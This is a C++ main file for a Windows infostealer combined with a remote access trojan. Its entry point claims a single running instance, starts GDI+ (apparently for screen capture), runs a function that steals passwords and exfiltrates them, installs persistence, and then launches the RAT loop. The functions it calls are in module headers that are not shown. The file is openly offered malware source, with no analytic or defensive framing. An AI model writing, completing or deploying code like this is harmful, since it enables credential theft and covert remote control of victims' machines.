#include <windows.h>
#include <gdiplus.h>
#include <iostream>

#include "config.h"
#include "modules/sysinfo.h"
#include "modules/stealpass.h"
#include "modules/rat.h"

#pragma comment(lib, "gdiplus.lib")

int main() {
    SetConsoleOutputCP(CP_UTF8);
    bool first = ClaimRatInstance();

    ULONG_PTR gpToken = 0;
    Gdiplus::GdiplusStartupInput gpsi;
    Gdiplus::GdiplusStartup(&gpToken, &gpsi, nullptr);

    SysData sys = RunStealPassAndExfil();

    std::cout << "[*] rat id=" << sys.user << "@" << sys.host << "\n";
    if (!first) {


        std::cout << "[*] resident already running, single pass done\n";
        if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
        return 0;
    }
    InstallRatPersistence();
    RunRat(sys.user, sys.host);
    if (gpToken) Gdiplus::GdiplusShutdown(gpToken);
    return 0;
}
